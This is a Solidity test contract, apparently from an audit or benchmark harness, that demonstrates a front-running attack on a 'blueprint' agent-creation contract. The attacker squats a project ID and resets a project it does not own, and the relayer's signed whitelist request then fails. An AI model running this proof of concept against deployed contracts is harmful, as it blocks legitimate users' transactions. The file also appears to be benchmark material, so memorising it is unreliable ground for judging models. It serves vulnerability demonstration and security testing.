// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_90_L10_r1 is ExhibitHarness {
    MockERC721 nft;

    uint256 constant SIGNER_PK = 0xB0B;
    address signer;
    address relayer;
    address attacker;

    string prop = "base64proposal";
    string url = "https://app.crestal.network";

    function _setupProtocol() internal {
        nft = new MockERC721();
        signer = vm.addr(SIGNER_PK);
        relayer = vm.addr(0xE1A1);
        attacker = vm.addr(0xA77AC);
        // normal admin configuration
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, 1);
    }

    function _sign(bytes32 pid) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _agentCalldata(bytes32 pid) internal view returns (bytes memory) {
        return abi.encodeCall(
            blueprint.createAgentWithWhitelistUsersWithSig, (pid, prop, workerAddress, url, 1, _sign(pid))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _setupProtocol();

        bytes32 pidA = bytes32("fresh-project-A");
        bytes32 pidB = bytes32("fresh-project-B");

        // BEFORE: relayer submits builder's signed whitelist agent creation -> succeeds
        vm.prank(relayer);
        bool okBefore = _probe("whitelistAgentCreate", address(blueprint), _agentCalldata(pidA));
        assertTrue(okBefore, "probe before failed");

        // ATTACK: attacker front-runs the next signed request by squatting projectId B
        _attacker(attacker);
        vm.startPrank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidB, "squat", url);
        blueprint.upgradeProject(pidB); // attacker resets project state it does not own
        vm.stopPrank();

        // AFTER: relayer submits builder's fresh signed request for pidB -> blocked
        vm.prank(relayer);
        bool okAfter = _probe("whitelistAgentCreate", address(blueprint), _agentCalldata(pidB));
        assertFalse(okAfter, "vulnerability not demonstrated: relayer submission still works");
    }
}
